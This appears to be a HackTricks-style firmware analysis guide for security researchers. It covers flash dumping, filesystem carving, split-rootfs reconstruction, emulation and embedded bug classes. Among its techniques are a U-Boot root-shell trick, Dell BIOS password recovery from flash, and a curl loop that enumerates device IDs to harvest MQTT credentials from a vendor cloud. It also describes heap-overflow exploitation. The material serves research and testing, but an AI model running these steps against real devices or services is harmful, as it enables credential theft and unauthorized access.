# Firmware Analysis

{{#include ../../banners/hacktricks-training.md}}

For the firmware-decryption step in a DDS/RTPS service-access chain, see [the Unitree UPK compound pivot](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## **Introduction**

### Related resources

For acquisition from exposed hardware interfaces, see [UART console-assisted firmware dumping](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) and [SPI flash dumping](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). For a repeatable boot-time UART capture before console access, see [SCPI-controlled power and oscilloscope acquisition](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Firmware is essential software that enables devices to operate correctly by managing and facilitating communication between the hardware components and the software that users interact with. It's stored in permanent memory, ensuring the device can access vital instructions from the moment it's powered on, leading to the operating system's launch. Examining and potentially modifying firmware is a critical step in identifying security vulnerabilities.<sup>[[2]](#references)[[3]](#references)</sup>

## **Gathering Information**

**Gathering information** is a critical initial step in understanding a device's makeup and the technologies it uses. This process involves collecting data on:

- The CPU architecture and operating system it runs
- Bootloader specifics
- Hardware layout and datasheets
- Codebase metrics and source locations
- External libraries and license types
- Update histories and regulatory certifications
- Architectural and flow diagrams
- Security assessments and identified vulnerabilities

For this purpose, **open-source intelligence (OSINT)** tools are invaluable, as is the analysis of any available open-source software components through manual and automated review processes. Tools like [Coverity Scan](https://scan.coverity.com) and [Semmle’s LGTM](https://lgtm.com/#explore) offer free static analysis that can be leveraged to find potential issues.

## **Acquiring the Firmware**

Obtaining firmware can be approached through various means, each with its own level of complexity:

- **Directly** from the source (developers, manufacturers)
- **Building** it from provided instructions
- **Downloading** from official support sites
- Utilizing **Google dork** queries for finding hosted firmware files
- Accessing **cloud storage** directly, with tools like [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Intercepting **updates** via man-in-the-middle techniques
- **Extracting** from the device through connections like **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash), or **PICit**
- **Sniffing** for update requests within device communication
- Identifying and using **hardcoded update endpoints**
- **Dumping** from the bootloader or network
- **Removing and reading** the storage chip, when all else fails, using appropriate hardware tools

### UART-only logs: force a root shell via U-Boot env in flash

If UART RX is ignored (logs only), you can still force an init shell by **editing the U-Boot environment blob** offline:<sup>[[6]](#references)</sup>

1. Dump SPI flash with a SOIC-8 clip + programmer (3.3V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Locate the U-Boot env partition, edit `bootargs` to include `init=/bin/sh`, and **recompute the U-Boot env CRC32** for the blob.
3. Reflash only the env partition and reboot; a shell should appear on UART.

This is useful on embedded devices where the bootloader shell is disabled but the env partition is writable via external flash access.

### Disclosing protected code through a Firewall copy task

Some MCUs allow unprotected application code to call a protected-region gateway rather than read protected Flash directly. After obtaining application code execution, inspect each gateway task as a separate memory-transfer primitive. In the Cypherock X1 case, the STM32L4 Firewall call gate accepted a task, an external `data` pointer, a length, and a protected `address`. A write task failed to reject a `data` source pointer into Firewall Code. The caller could not read that code directly, yet the gateway itself could copy it into protected non-volatile storage that a permitted read task exposed.<sup>[[15]](#references)</sup>

To reproduce this class of disclosure, identify a writable protected storage page with a corresponding read task, set the write source to successive protected-code addresses, and read back the staged bytes. Check the storage medium before repeating writes: in this case it was Flash, so a page needed erasing before reuse. The researchers used a routine that erased and restored the valid Secure Data Storage contents, then staged code in the remaining free space rather than overwriting wallet data. This requires code execution on the MCU and a reachable call gate; it is not a direct read bypass from an unauthenticated host.<sup>[[15]](#references)</sup>

The recovered code can expose [firmware-update and boot-integrity trust gaps](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## Analyzing the firmware

Now that you **have the firmware**, you need to extract information about it to know how to treat it. Different tools you can use for that:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

If you don't find much with those tools check the **entropy** of the image with `binwalk -E <bin>`, if low entropy, then it's not likely to be encrypted. If high entropy, Its likely encrypted (or compressed in some way).

Moreover, you can use these tools to extract **files embedded inside the firmware**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Or [**binvis.io**](https://binvis.io/#/) ([code](https://code.google.com/archive/p/binvis/)) to inspect the file.

### Raw display assets in external flash

An external SPI dump is not necessarily the MCU's executable firmware. For a Cortex-M target, compare the start of each candidate code region with the device memory map: a normal vector table begins with a plausible SRAM stack pointer and reset-handler address in executable memory. A missing vector table at offset zero alone does not prove the entire chip has no code; inspect other offsets and the boot arrangement. If `binwalk` finds no container, inspect raw bytes and correlate flash read addresses from a [decoded SPI capture](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) with actions that load new screens.<sup>[[14]](#references)</sup>

For a display-asset region, try candidate pixel formats and dimensions instead of assuming PNG/JPEG. The cited device used **80×160 RGB565 little-endian** frames: at two bytes per pixel, a frame is **25,600 bytes** (25 KiB), not 24 kilobits. A decoded flash-read address identified the screen asset's offset; the researcher converted a prepared image with `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, replaced the equally sized asset in the original dump, wrote it with `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin`, and confirmed the new image on the display. This demonstrates writable *external display assets*, not extraction or reflashing of the MCU's internal firmware. Keep the original dump and verify dimensions, byte order, offset, and replacement length before any write.<sup>[[14]](#references)</sup>

### Differential flash analysis and recoverable XOR secret stores

When a firmware setting has no documented storage format, first take several matching flash reads, change **exactly one** setting, dump the complete chip again, and compare offsets. Repeating the experiment with controlled values distinguishes the setting from counters and write metadata; changes at new offsets rather than in place indicate an append-only or log-structured store. Keep deleted/tombstoned entries because their payload bytes may remain recoverable.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

After locating the region, extract the firmware modules with tools such as `binwalk` and reverse the writer/validator in Ghidra. Confirm field boundaries, padding, key indexing, and key derivation in code instead of inferring the scheme only from ciphertext patterns.<sup>[[12]](#references)</sup>

#### Recover keys from encrypted zero padding

As described in [XOR-based encryption](../../crypto/symmetric/#xor-based-encryption), known plaintext reveals keystream bytes at the same offsets. A fixed-size field is especially exposed when its zero padding spans every index of a repeating XOR key: the encrypted padding reveals those key bytes directly because `0x00 XOR key_byte = key_byte`. If every key index is covered, reconstruct the key from the ciphertext tail and decrypt the populated bytes.<sup>[[12]](#references)</sup>

Dell's vulnerable DVAR BIOS-password format is a concrete example: byte `0` of a 32-byte field is plaintext, while bytes `1..31` use a repeating 20-byte key.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

For a password length `L`, positions `L..31` were zero before XOR. When `L <= 12`, those positions cover every key index, so the complete key and password are recovered without brute force:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### Lift keys from historical records

Do not analyze each record independently. The DVAR key is derived approximately as `modified_md5(device_seed || variable_GUID || password[0])`: the device seed and GUID are fixed, and the only password-dependent input is the clear first byte. This gives at most 256 keys per device and makes records beginning with the same byte share a key. Group active and deleted records by that byte; a short historical record can leak the full key through padding and decrypt a current longer record whose own padding is insufficient. Password rotation can therefore increase exposure when old ciphertext is tombstoned rather than erased.<sup>[[12]](#references)</sup>

The [`dellpwn`](https://github.com/R3n5k1/dellpwn) tool locates DVAR, validates candidate records, recovers passwords, and can display raw stored/key bytes. Build it from a checkout and scan a verified flash image as follows:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

For custom parsers, reject false positives with record structure, printable-character constraints, zero-padding checks, key entropy, and consistency where the key wraps. If repeated dumps show sparse per-write bit flips, enumerate the observed masks and rank corrections with these constraints, but report ambiguous characters instead of presenting heuristic output as exact recovery.<sup>[[12]](#references)</sup>

Password verifiers should store a salted, iterated one-way hash rather than reversible ciphertext, and log-structured stores should securely remove superseded secret material.<sup>[[12]](#references)</sup>

### Getting the Filesystem

With the previous commented tools like `binwalk -ev <bin>` you should have been able to **extract the filesystem**.\
Binwalk usually extracts it inside a **folder named as the filesystem type**, which usually is one of the following: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### Manual Filesystem Extraction

Sometimes, binwalk will **not have the magic byte of the filesystem in its signatures**. In these cases, use binwalk to **find the offset of the filesystem and carve the compressed filesystem** from the binary and **manually extract** the filesystem according to its type using the steps below.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Run the following **dd command** carving the Squashfs filesystem.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Alternatively, the following command could also be run.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- For squashfs (used in the example above)

`$ unsquashfs dir.squashfs`

Files will be in "`squashfs-root`" directory afterwards.

- CPIO archive files

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- For jffs2 filesystems

`$ jefferson rootfsfile.jffs2`

- For ubifs filesystems with NAND flash

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### Repacking a SquashFS rootfs inside a raw flash image

To modify a SquashFS root filesystem in a raw flash dump, obtain the partition's start and length from the target's partition table, then carve only that region. In the documented 128-MiB Contra Pocket Player dump, the rootfs starts at LBA 32768 and spans 133120 512-byte sectors (65 MiB). Rebuild it with the original gzip compression and 131072-byte block size. Check that the result fits the partition before writing it into a copy of the full dump. The final RockUSB write is device-specific; this workflow does not bypass firmware-signature checks on other devices.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Use a case-sensitive filesystem for extraction and repacking. This rootfs contains both `libMali.so` and `libmali.so` symlinks. On a case-insensitive macOS volume, `unsquashfs` cannot create both; the missing link can prevent RetroArch from launching after reflashing. Check that both links survived extraction before rebuilding the image.<sup>[[20]](#references)</sup>

For partition-table interpretation, see [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). For signature-verification context, see [Firmware Integrity](firmware-integrity.md).

### Reconstructing split embedded root filesystems

If a raw eMMC/SSD dump contains a valid filesystem header but its metadata offsets extend beyond the nominal partition, do not immediately classify it as corrupt. Embedded boot code can assemble the real root device from multiple physical ranges with Device Mapper, so carving one GPT partition produces only the first segment.<sup>[[9]](#references)</sup>

#### Triage the complete media image

First verify that acquisition has finished, the size is stable, and no writer still holds the image. If the filename encodes a start/end address, compare that range with the actual byte count. Recover the GPT in read-only mode and attach only the required range; do **not** run `vgchange -ay` against an untrusted physical volume on the workstation because volume-group collisions and unintended writes are possible.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Prefer a disposable VM when the original init logic or an LVM stack must see the whole image. Historical boot logs from a standard boot partition are especially useful: the bootloader may have logged proprietary-container offsets, component lengths, slot selection, alignment rules, and signature verification. Use those values to carve an embedded command line/kernel/initramfs, then validate each output independently with `file`, magic bytes, and `binwalk`; reading to end-of-container can accidentally append an initrd, ACPI object, or signature to the kernel.<sup>[[9]](#references)</sup>

#### Recover the boot-time block map

Extract the kernel's initramfs and reverse its `/init` plus any storage libraries. In [Reversing Tools & Basic Methods](../../reversing/reversing-tools-basic-methods/), follow string references for `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64`, and partition paths; then trace the code that selects the active A/B slot and builds the table. Useful radare2 starting points are `r2 -A init`, `afl`, `pdf @ main`, and `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

The linear target maps consecutive ranges of a virtual device onto ranges of one or more backing devices. A recovered two-segment table commonly has this shape (all positions and lengths are 512-byte sectors):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Reproduce the machine-code arithmetic exactly, including integer width, shifts, and unit conversions. For example, the following expression floors a byte size to a 4-KiB boundary and only then converts it to 512-byte sectors; replacing it with `p4_bytes // 512` shifts the selected tail by `p4_bytes % 4096` whenever the partition is not page-aligned.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Reconstruct a flat analysis image by copying the ranges in table order with bounded chunks rather than loading the complete media dump into memory. This also avoids creating host-side mapper devices. Keep the GPT-derived offsets, reversed sector counts, and resulting output length as separate assertions.<sup>[[9]](#references)</sup>

#### Distinguish corruption from a constant reconstruction error

For SquashFS, check the `hsqs` magic and decode the little-endian 64-bit `bytes_used` field at superblock offset 40 before running `unsquashfs`. If extraction fails in several unrelated structures, search a broad window around the expected positions and require strong structural candidates: a decompressible metadata block, several consecutive valid directory entries, plausible inode fields, a root inode consistent with the inode count, or valid integrity-metadata structure. A single magic match is insufficient.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

When the same signed delta makes independent structures valid—for example, directory metadata and a verity record—the likely cause is a systematic segment-start error rather than missing bytes. Return to the reversed arithmetic and look for discarded remainders, signedness, overflow, or sector/page rounding before attempting orphan recovery or patching filesystem metadata.<sup>[[9]](#references)</sup>

Finally, keep protection boundaries separate: TPM-sealed LUKS volumes protect data confidentiality, whereas a signed dm-verity mapping protects root-filesystem integrity. A software TPM does not recover a key sealed to the original physical TPM, and booting a modified SquashFS through a research-only init that omits verity verification does not forge its signature or break dm-verity.<sup>[[9]](#references)</sup>

## Analyzing Firmware

Once the firmware is obtained, it's essential to dissect it for understanding its structure and potential vulnerabilities. This process involves utilizing various tools to analyze and extract valuable data from the firmware image.

### Initial Analysis Tools

For additional firmware-analysis tools and reading, see the [firmware section of Third-Party Tools and Resources](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

A set of commands is provided for initial inspection of the binary file (referred to as `<bin>`). These commands help in identifying file types, extracting strings, analyzing binary data, and understanding the partition and filesystem details:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

To assess the encryption status of the image, the **entropy** is checked with `binwalk -E <bin>`. Low entropy suggests a lack of encryption, while high entropy indicates possible encryption or compression.

For extracting **embedded files**, tools and resources like the **file-data-carving-recovery-tools** documentation and **binvis.io** for file inspection are recommended.

### Extracting the Filesystem

Using `binwalk -ev <bin>`, one can usually extract the filesystem, often into a directory named after the filesystem type (e.g., squashfs, ubifs). However, when **binwalk** fails to recognize the filesystem type due to missing magic bytes, manual extraction is necessary. This involves using `binwalk` to locate the filesystem's offset, followed by the `dd` command to carve out the filesystem:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Afterwards, depending on the filesystem type (e.g., squashfs, cpio, jffs2, ubifs), different commands are used to manually extract the contents.

### Filesystem Analysis

With the filesystem extracted, the search for security flaws begins. Attention is paid to insecure network daemons, hardcoded credentials, API endpoints, update server functionalities, uncompiled code, startup scripts, and compiled binaries for offline analysis.

**Key locations** and **items** to inspect include:

- **etc/shadow** and **etc/passwd** for user credentials
- SSL certificates and keys in **etc/ssl**
- Configuration and script files for potential vulnerabilities
- Embedded binaries for further analysis
- Common IoT device web servers and binaries

Several tools assist in uncovering sensitive information and vulnerabilities within the filesystem:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) and [**Firmwalker**](https://github.com/craigz28/firmwalker) for sensitive information search
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) for comprehensive firmware analysis
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), and [**EMBA**](https://github.com/e-m-b-a/emba) for static and dynamic analysis

### Security Checks on Compiled Binaries

Both source code and compiled binaries found in the filesystem must be scrutinized for vulnerabilities. Tools like **checksec.sh** for Unix binaries and **PESecurity** for Windows binaries help identify unprotected binaries that could be exploited.

## Harvesting cloud config and MQTT credentials via derived URL tokens

Many IoT hubs fetch their per-device configuration from a cloud endpoint that looks like:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

During firmware analysis you may find that `<token>` is derived locally from the device ID using a hardcoded secret, for example:

- token = MD5( deviceId || STATIC_KEY ) and represented as uppercase hex

This design enables anyone who learns a deviceId and the STATIC_KEY to reconstruct the URL and pull cloud config, often revealing plaintext MQTT credentials and topic prefixes.

Practical workflow:

1) Extract deviceId from UART boot logs

- Connect a 3.3V UART adapter (TX/RX/GND) and capture logs:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Look for lines printing the cloud config URL pattern and broker address, for example:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Recover STATIC_KEY and token algorithm from firmware

- Load binaries into Ghidra/radare2 and search for the config path ("/pf/") or MD5 usage.
- Confirm the algorithm (e.g., MD5(deviceId||STATIC_KEY)).
- Derive the token in Bash and uppercase the digest:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Harvest cloud config and MQTT credentials

- Compose the URL and pull JSON with curl; parse with jq to extract secrets:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Abuse plaintext MQTT and weak topic ACLs (if present)

- Use recovered credentials to subscribe to maintenance topics and look for sensitive events:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Enumerate predictable device IDs (at scale, with authorization)

- Many ecosystems embed vendor OUI/product/type bytes followed by a sequential suffix.
- You can iterate candidate IDs, derive tokens and fetch configs programmatically:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Notes
- Always obtain explicit authorization before attempting mass enumeration.
- Prefer emulation or static analysis to recover secrets without modifying target hardware when possible.


The process of emulating firmware enables **dynamic analysis** either of a device's operation or an individual program. This approach can encounter challenges with hardware or architecture dependencies, but transferring the root filesystem or specific binaries to a device with matching architecture and endianness, such as a Raspberry Pi, or to a pre-built virtual machine, can facilitate further testing.

### Emulating Individual Binaries

For examining single programs, identifying the program's endianness and CPU architecture is crucial.

#### Example with MIPS Architecture

To emulate a MIPS architecture binary, one can use the command:

```bash
file ./squashfs-root/bin/busybox
```

And to install the necessary emulation tools:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

For MIPS (big-endian), `qemu-mips` is used, and for little-endian binaries, `qemu-mipsel` would be the choice.

#### ARM Architecture Emulation

For ARM binaries, the process is similar, with the `qemu-arm` emulator being utilized for emulation.

### Full System Emulation

Tools like [Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit), and others, facilitate full firmware emulation, automating the process and aiding in dynamic analysis.

### Reconstructing split and verified root filesystems for emulation

If a SquashFS superblock is readable but inode, directory, or fragment-table offsets are impossible, do not immediately patch `unsquashfs`. Reverse the early boot binary and reproduce the block-device graph it creates: embedded systems may expose a nominal root partition but construct the real filesystem with a `dm-linear` mapping that appends sectors borrowed from another partition. Superblock-only checks can succeed even when every later metadata block is displaced.<sup>[[11]](#references)</sup>

Preserve the firmware's arithmetic exactly. In particular, identify whether lengths are bytes, 512-byte sectors, or 4 KiB pages; reproduce shifts and truncation in their original order; and account for bank-dependent tail regions in A/B layouts. For example, `(partition_bytes >> 12) << 3` first truncates to a 4 KiB boundary and only then expresses the result in 512-byte sectors; replacing it with `partition_bytes // 512` can move the appended extent by a few kilobytes and corrupt all downstream SquashFS tables.<sup>[[11]](#references)</sup>

A useful validation workflow is:<sup>[[11]](#references)</sup>

1. Recover each `dm-linear` segment's source device, start sector, and length from the verifier/init binary.
2. Concatenate or map the extents without changing their alignment semantics.
3. If extraction still fails, search only a small window around the predicted boundary and require several consecutive valid metadata structures, rather than accepting a plausible superblock alone.
4. Run an unmodified `unsquashfs` against the reconstructed image; successful traversal of all directories and fragments is stronger evidence than `unsquashfs -stat`.

#### Analyst-controlled dm-verity replacement

When the analyst controls the QEMU kernel, initramfs, and virtual disks, a modified root can be booted by replacing the vendor's verification PID 1 with a small statically linked init. This is a **lab boot-chain substitution**, not a break of dm-verity, its RSA signature, Secure Boot, or a TPM-sealed key.<sup>[[11]](#references)</sup>

The replacement init should mirror the operational parts of the original boot path: mount `devtmpfs`, call `setsid()`, connect `/dev/console` to file descriptors 0–2, mount `/proc` and `/sys`, wait for the supplied block device, mount the edited root read-only, detach the old-root pseudo-filesystems, move the new mount onto `/`, `chroot`, and `execve()` the firmware's original `/sbin/init`. Detaching `/dev`, `/proc`, and `/sys` **before** `MS_MOVE` avoids accidentally detaching mount points belonging to the new root.<sup>[[11]](#references)</sup>

Keep mutable device state separate from the modified immutable root. A qcow2 overlay can preserve the original disk's LVM state while a second read-only virtio disk supplies the edited SquashFS:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### Offline image-state debugging

Inspect persistent state outside the guest when slow boots, destructive startup scripts, or unreliable console logging obscure the failure. Never attach an overlay that a running VM is using; expose it with `qemu-nbd`, constrain LVM discovery to the intended NBD partition, and deactivate the volume group before disconnecting it.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

For repeatable fault isolation, write timestamped marker files to a stable writable volume and verify them offline; `/dev/kmsg`, FIFOs, and transient consoles can produce false negatives through rate limiting or early process death. Also compare exact interfaces across layers before changing unrelated code: `uname -r` versus `/lib/modules/`, on-disk ext4 features versus kernel configuration, and the Mesa `libGL` generation versus DRI driver ABI and PCI-derived driver names. A component can exist and even `dlopen()` successfully while remaining unusable because its consumer expects a different ABI.<sup>[[11]](#references)</sup>

## Dynamic Analysis in Practice

At this stage, either a real or emulated device environment is used for analysis. It's essential to maintain shell access to the OS and filesystem. Emulation may not perfectly mimic hardware interactions, necessitating occasional emulation restarts. Analysis should revisit the filesystem, exploit exposed webpages and network services, and explore bootloader vulnerabilities. Firmware integrity tests are critical to identify potential backdoor vulnerabilities.

## Runtime Analysis Techniques

Runtime analysis involves interacting with a process or binary in its operating environment, using tools like gdb-multiarch, Frida, and Ghidra for setting breakpoints and identifying vulnerabilities through fuzzing and other techniques.

For embedded targets without a full debugger, **copy a statically-linked `gdbserver`** to the device and attach remotely:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### Zigbee / radio-co-processor message mapping

On IoT hubs the RF stack is often split between a **radio MCU** and a Linux userland process. A useful workflow is to map the path:<sup>[[8]](#references)</sup>

1. **RF frame** on the air
2. **controller-side parser** on the radio MCU
3. **serial/UART text or TLV protocol** forwarded to Linux (for example `/dev/tty*`)
4. **application dispatcher** in the main daemon
5. **protocol-specific handler / state machine**

This architecture creates two reversing targets instead of one. If the controller converts binary radio frames into a textual protocol such as `Group,Command,arg1,arg2,...`, recover:

- The **message groups** and dispatch tables
- Which messages can come from the **network** versus the controller itself
- The exact **manufacturer-specific discriminator fields** (for example Zigbee `manufacturer_code` and custom `cluster_command`)
- Which handlers are only reachable during **commissioning**, discovery, or firmware/model download phases

For Zigbee specifically, capture pairing traffic and check whether the target still relies on the default **Link Key** `ZigBeeAlliance09`. If so, sniffing commissioning traffic may expose the **Network Key**. Zigbee 3.0 install codes reduce this exposure, so note whether the tested device actually enforces them.

### Manufacturer-specific protocol handlers and FSM-gated reachability

Vendor-specific Zigbee/ZCL commands are often a better target than standardized clusters because they feed **custom parsing code** and internal **FSMs** with less battle-tested validation.<sup>[[8]](#references)</sup>

Practical workflow:

- Reverse the command dispatcher until you find the **vendor-only handler**.
- Recover the **FSM state**, **event**, **check**, **action**, and **next-state** tables.
- Identify **transitional states** that auto-advance and retry/error branches that eventually reset or free attacker-controlled state.
- Confirm which legitimate protocol exchanges are required to place the daemon in the vulnerable state instead of assuming the buggy handler is always reachable.

For timing-sensitive protocols, packet replay from a Python framework may be too slow. A more reliable approach is to emulate a legitimate device on real hardware (for example an **nRF52840**) with a vendor-grade stack so you can expose the correct **endpoints**, **attributes**, and commissioning timing.

### Fragmented-download bug class in embedded daemons

A recurring firmware bug class appears in **fragmented blob/model/configuration downloads**:<sup>[[8]](#references)</sup>

1. The **first fragment** (`offset == 0`) stores `ctx->total_size` and allocates `malloc(total_size)`.
2. Later fragments only validate the attacker-controlled **packet-local** fields such as `packet_total_size >= offset + chunk_len`.
3. The copy uses `memcpy(&ctx->buffer[offset], chunk, chunk_len)` without checking against the **original allocated size**.

This lets an attacker send:

- A first valid fragment with a **small** declared total size to force a small heap allocation.
- A later fragment with the **expected offset** but a larger `chunk_len`.
- A forged packet-local size that satisfies the fresh checks while still overflowing the originally allocated buffer.

When the vulnerable path sits behind commissioning logic, exploitation must include enough **device emulation** to drive the target into the expected model-download or blob-download state before sending the malformed fragments.

### Protocol-driven `free()` triggers

In embedded daemons, the easiest way to trigger heap metadata exploitation is often not "wait for cleanup" but **force the protocol's own error handling**:<sup>[[8]](#references)</sup>

- Send malformed follow-up fragments to push the FSM into **retry** or **error** states.
- Exceed the retry threshold so the daemon **resets context** and frees the corrupted buffer.
- Use this predictable `free()` to trigger allocator-side primitives before the process crashes for unrelated reasons.

This is especially useful against **musl/uClibc/dlmalloc-like** allocators in embedded Linux, where corrupting chunk metadata can turn unlink/unbin logic into a write primitive. A stable pattern is to corrupt a **size field** to redirect allocator traversal into **fake chunks staged inside the overflowed buffer**, instead of immediately clobbering real bin pointers and crashing the process.

## Binary Exploitation and Proof-of-Concept

Developing a PoC for identified vulnerabilities requires a deep understanding of the target architecture and programming in lower-level languages. Binary runtime protections in embedded systems are rare, but when present, techniques like Return Oriented Programming (ROP) may be necessary.

### uClibc fastbin exploitation notes (embedded Linux)

